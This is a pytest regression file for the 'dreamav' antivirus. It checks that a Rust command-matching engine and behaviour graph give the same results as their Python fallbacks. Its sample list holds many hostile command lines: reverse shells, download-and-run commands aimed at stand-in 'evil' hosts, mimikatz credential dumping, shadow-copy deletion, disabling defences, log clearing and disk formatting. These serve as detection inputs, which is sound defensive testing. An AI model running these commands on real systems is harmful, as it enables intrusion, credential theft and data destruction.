"""0.105.0 regression tests: Rust active-defense hot paths (guardcmd + behaviorgraph).

Covers:
- Rust command-line rule engine: lazy load, unsupported lookaround fallback,
  full parity with Python fallback, disabled rules and benign controls;
- Python regexes are not compiled eagerly when the Rust engine is available;
- Rust bounded behavior graph: ingest/explain/status/reset parity with the
  Python reference, duplicate-edge counting, TTL pruning and handle closing.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from dreamav import rust_core
from dreamav.guard import rules as rules_mod
from dreamav.guard.behavior_graph import BehaviorGraph
from dreamav.guard.rules import (
    COMMAND_RULES,
    match_command_rule,
    match_command_rules,
    match_sensitive_command_rule,
)

pytestmark = pytest.mark.skipif(
    not (rust_core.available() and rust_core.guardcmd_available()
         and rust_core.behaviorgraph_available()),
    reason="deployed dreamav_core.dll lacks guardcmd/behaviorgraph ops",
)

COMMAND_SAMPLES = (
    r"powershell.exe -NoP -enc SQBFAFgA",
    r"powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"",
    r"certutil.exe -urlcache -split -f http://x/a.exe C:\temp\a.exe",
    r"bitsadmin /transfer job http://x/a.exe C:\temp\a.exe",
    r"mshta.exe https://evil/x.hta",
    r"regsvr32.exe /s /u /i:https://evil/x.sct scrobj.dll",
    r"wmic.exe process call create \"cmd /c whoami\"",
    r"vssadmin.exe delete shadows /all /quiet",
    r"wbadmin delete catalog -quiet",
    r"bcdedit.exe /set {default} recoveryenabled No",
    r"netsh advfirewall set allprofiles state off",
    r"sc.exe create Demo binPath= C:\Users\Public\evil.exe",
    r"msiexec.exe /i https://evil/a.msi /qn",
    r"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v X /d evil.exe",
    r"net.exe user attacker P@ss /add",
    r"curl.exe -o C:\temp\a.exe https://evil/a.exe",
    r"schtasks.exe /create /tn X /tr evil.exe",
    r"certutil.exe -decode C:\Temp\a.b64 C:\Temp\a.exe",
    r"rundll32 C:\Users\Public\a.dll,Start",
    r"regsvr32 /s C:\Users\Public\a.dll",
    r"mshta C:\Users\Public\a.hta",
    r'forfiles /p C:\Windows /c "cmd /c calc"',
    r"pcalua -a C:\temp\a.exe",
    r"installutil C:\Users\Public\a.dll",
    r"MpCmdRun.exe -RemoveDefinitions -All",
    r'powershell -c "Get-WmiObject Win32_ShadowCopy | ForEach-Object {$_.Delete()}"',
    r"schtasks /create /tn X /xml C:\Users\Public\t.xml",
    r"rundll32.exe url.dll,FileProtocolHandler http://evil/a.exe",
    r"regsvr32.exe /s C:\x\a.sct",
    r"cmstp.exe /s C:\temp\a.inf",
    r"msbuild.exe C:\Users\Public\a.xml",
    r"wsl.exe cmd.exe /c calc",
    r"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
    r"nc.exe -e cmd.exe 1.2.3.4 4444",
    r"ngrok.exe tcp 3389",
    r"powershell.exe -File C:\Users\Public\a.ps1",
    r"cmd.exe /c C:\Users\Public\a.exe",
    r"curl.exe http://evil/a.sh | bash",
    r"reg add HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server /v fDenyTSConnections /d 0",
    r"net share data=C:\Users\Public",
    r"net use \\host\C$",
    r"mimikatz.exe \"sekurlsa::logonpasswords\"",
    r"sc.exe stop wuauserv",
    r"type secret > C:\temp\a.txt:hidden",
    r"wmic process list /format:https://evil/a.xsl",
    r"mshta vbscript:CreateObject(\"WScript.Shell\").Run(\"calc\")",
    r"wscript C:\Users\Public\a.vbs",
    r"powershell -c \"[Reflection.Assembly]::Load($bytes)\"",
    r"netsh advfirewall firewall add rule name=X dir=in action=allow protocol=TCP localport=4444",
    r"echo 127.0.0.1 update.microsoft.com >> C:\Windows\System32\drivers\etc\hosts",
    r"route add 10.0.0.0 mask 255.0.0.0 192.168.1.1 -p",
    r"netsh interface ipv4 set dns name=Wi-Fi static 8.8.8.8",
    r"netsh winhttp set proxy 127.0.0.1:8080",
    r"schtasks /create /tn X /tr evil.exe /sc onlogon",
    r"winrm quickconfig -quiet",
    r"sc.exe \\host create Updater binPath= C:\\Users\\Public\\x.exe",
    # 含前瞻/后顾的 Python 回退补评规则
    r"powershell.exe -WindowStyle Hidden -Command Get-Process",
    r"net user alice P@ssw0rd",
    # 敏感动作规则
    r"bootsect.exe /nt60 SYS /mbr",
    r"format C: /q /y",
    r"diskpart /s C:\Temp\wipe.txt",
    r"wevtutil.exe cl Security",
    r"auditpol /clear /y",
    r"manage-bde.exe -off C:",
    r"cipher /w:C:\Temp\wipe",
    # 良性对照
    r"C:\Windows\System32\notepad.exe",
    r"powershell.exe -NoProfile -Command Get-Process",
    r"certutil.exe -hashfile sample.exe SHA256",
    r"sc.exe query Demo",
    r"net.exe user",
    r"bcdedit.exe /enum",
    r"powershell.exe -WindowStyle Normal -Command Get-Process",
    r"net share delete=notexists",
    r"net user bob /delete",
    r"manage-bde -status C:",
    r"Get-Volume",
    r"",
)


def _command_snapshot(command: str, disabled=frozenset()):
    first = match_command_rule(command, disabled=disabled)
    all_ids = tuple(rule.id for rule in match_command_rules(command, disabled=disabled))
    sensitive = match_sensitive_command_rule(command, disabled=disabled)
    return (
        first.id if first is not None else None,
        all_ids,
        sensitive.id if sensitive is not None else None,
    )


def test_command_engine_uses_rust_and_splits_unsupported_rules() -> None:
    status = rules_mod.command_engine_status()
    assert status["backend"] == "rust"
    assert status["state"] == "ready"
    assert status["rule_count"] == len(COMMAND_RULES)
    assert status["rule_count"] == status["supported"] + len(status["unsupported"])
    assert {"cmd.ps_hidden", "cmd.share_create", "cmd.net_user_password"} <= set(
        status["unsupported"]
    )


def test_guardcmd_direct_c_abi_matches_json_engine() -> None:
    assert rust_core.guardcmd_uses_direct_match()
    assert rules_mod._guardcmd_ensure()
    disabled_sets = (
        frozenset(),
        frozenset({"cmd.powershell_download", "cmd.vssadmin_shadow_delete"}),
    )
    for command in COMMAND_SAMPLES:
        for disabled in disabled_sets:
            for mode in ("first", "sensitive_first", "all"):
                direct = rust_core.guardcmd_match_direct(command, mode, disabled)
                assert direct is not None, (mode, command)
                legacy = rust_core.call(
                    "guardcmd.match", command=command, mode=mode,
                    disabled=sorted(disabled),
                )
                assert direct == [m["index"] for m in legacy["matches"]], (mode, command)
    assert rust_core.guardcmd_match_direct(r"powershell.exe -NoP -enc SQBFAFgA") == [
        next(i for i, rule in enumerate(COMMAND_RULES) if rule.id == "cmd.powershell_encoded")
    ]
    assert rust_core.guardcmd_match_direct("", "all", ()) == []
    assert rust_core.guardcmd_match_direct("benign command", "first", ()) == []
    assert rust_core.guardcmd_match_direct("x", "invalid-mode", ()) is None


def test_command_engine_rust_and_python_fallback_parity() -> None:
    assert rules_mod._guardcmd_ensure()
    disabled_sets = (frozenset(), frozenset({"cmd.powershell_download",
                                             "cmd.vssadmin_shadow_delete"}))
    rust_results = {
        (command, disabled): _command_snapshot(command, disabled)
        for command in COMMAND_SAMPLES
        for disabled in disabled_sets
    }
    original_state = rules_mod._GUARDCMD_STATE
    try:
        rules_mod._GUARDCMD_STATE = "disabled"  # 强制走原 Python 全量正则实现
        python_results = {
            (command, disabled): _command_snapshot(command, disabled)
            for command in COMMAND_SAMPLES
            for disabled in disabled_sets
        }
    finally:
        rules_mod._GUARDCMD_STATE = original_state
    for key, rust_value in rust_results.items():
        assert rust_value == python_results[key], key
    # 样本必须真实覆盖到普通规则、敏感规则与不兼容规则
    assert match_command_rule(r"powershell.exe -NoP -enc SQBFAFgA").id == "cmd.powershell_encoded"
    assert match_sensitive_command_rule(r"format C: /q /y").id == "cmd.format_drive"
    assert match_command_rule(
        r"powershell.exe -WindowStyle Hidden -Command Get-Process"
    ).id == "cmd.ps_hidden"
    assert match_command_rule(r"net share data=C:\Users\Public").id == "cmd.share_create"
    assert match_command_rule(r"net user alice P@ssw0rd").id == "cmd.net_user_password"


def test_python_regexes_are_lazy_when_rust_engine_available() -> None:
    repo_root = Path(__file__).resolve().parents[1]
    code = (
        "import json; from dreamav.guard import rules; "
        "st = rules.command_engine_status(); "
        "print(json.dumps({'backend': st['backend'], "
        "'command_re': rules._PY_COMMAND_RE is not None, "
        "'sensitive_re': rules._PY_SENSITIVE_RE is not None}))"
    )
    env = os.environ.copy()
    env["PYTHONPATH"] = str(repo_root)
    proc = subprocess.run(
        [sys.executable, "-c", code],
        cwd=str(repo_root), env=env, capture_output=True, text=True,
        timeout=60, check=True,
    )
    payload = json.loads(proc.stdout.strip().splitlines()[-1])
    assert payload == {"backend": "rust", "command_re": False, "sensitive_re": False}


def _graph_events():
    return [
        ({"pid": 1234, "name": "evil.exe", "kind": "file", "action": "observed",
          "path": r"C:\Temp\drop.exe", "verdict": "suspicious", "rule": "file.drop",
          "detail": "drop"}, 50.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "registry", "action": "tamper",
          "path": r"HKCU\Software\Run\x", "verdict": "malicious", "rule": "reg.run",
          "severity": "critical"}, 51.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "network", "action": "connection",
          "path": "1.2.3.4:443", "verdict": "suspicious", "rule": "net.c2"}, 52.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "file", "action": "observed",
          "path": r"C:\Temp\drop.exe", "verdict": "info", "rule": "other",
          "detail": ""}, 53.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "process",
          "action": "process_create", "path": r"C:\Temp\evil.exe",
          "verdict": "clean", "rule": ""}, 54.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "memory", "action": "write",
          "memory_address": "0x1000", "verdict": "error"}, 55.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "service",
          "action": "service_create", "path": "evilSvc", "severity": "high"}, 56.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "task", "action": "task_create",
          "name": "EvilTask", "verdict": "weird"}, 57.0),  # noqa: F601 - 故意覆盖进程名
        ({"pid": 1234, "name": "evil.exe", "kind": "driver", "action": "load",
          "path": r"C:\Windows\System32\evil.sys", "verdict": "malicious",
          "rule": "drv.bad"}, 58.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "weird", "action": "zap",
          "name": "Thing", "verdict": "suspicious"}, 59.0),  # noqa: F601 - 故意覆盖进程名
        ({"pid": 0, "kind": "network", "action": "net_connect",
          "remote": "8.8.8.8:53", "verdict": "info"}, 60.0),
        ({"pid": "99", "name": "x", "kind": "file", "action": "observed",
          "path": "", "verdict": "clean"}, 61.0),
        ({"pid": 1234, "name": "evil.exe", "kind": "file", "action": "observed",
          "path": r"C:\Temp\drop.exe", "verdict": "malicious",
          "rule": "file.bad"}, 300.0),
    ]


def _normalized_explain(result):
    out = dict(result)
    out["nodes"] = sorted(out.get("nodes", []), key=lambda node: node.get("id", ""))
    return out


def test_behavior_graph_rust_and_python_parity() -> None:
    rust_graph = BehaviorGraph(use_rust=True)
    python_graph = BehaviorGraph(use_rust=False)
    assert rust_graph.backend == "rust"
    assert python_graph.backend == "python"
    try:
        for event, now in _graph_events():
            assert rust_graph.ingest(dict(event), now=now) == python_graph.ingest(
                dict(event), now=now
            )
        assert rust_graph.status() == python_graph.status()
        for query, depth, limit in (
            ("evil.exe", 2, 40),
            ("1.2.3.4", 1, 40),
            ("nomatch", 2, 40),
            ("", 2, 40),
            ("proc:1234", 3, 5),
            (r"C:\Temp\drop.exe", 2, 2),
        ):
            assert _normalized_explain(rust_graph.explain(query, depth=depth, limit=limit)) == (
                _normalized_explain(python_graph.explain(query, depth=depth, limit=limit))
            ), query
        rust_graph.reset()
        python_graph.reset()
        assert rust_graph.status() == python_graph.status()
        assert rust_graph.status()["events"] == 0
    finally:
        rust_graph.close()
        python_graph.close()


def test_behavior_graph_ttl_pruning_and_close_fallback() -> None:
    graph = BehaviorGraph(ttl_s=60.0, use_rust=True)
    assert graph.backend == "rust"
    first = {"pid": 7, "name": "a.exe", "kind": "file", "action": "observed",
             "path": r"C:\Temp\a.exe", "verdict": "info"}
    second = {"pid": 8, "name": "b.exe", "kind": "file", "action": "observed",
              "path": r"C:\Temp\b.exe", "verdict": "suspicious"}
    graph.ingest(first, now=10.0)
    assert graph.status()["nodes"] == 2
    graph.ingest(second, now=200.0)
    status = graph.status()
    assert status["pruned"] > 0
    assert graph.pruned > 0
    graph.close()
    assert graph.backend == "python"
    graph.ingest(second, now=500.0)
    assert graph.status()["events"] >= 1
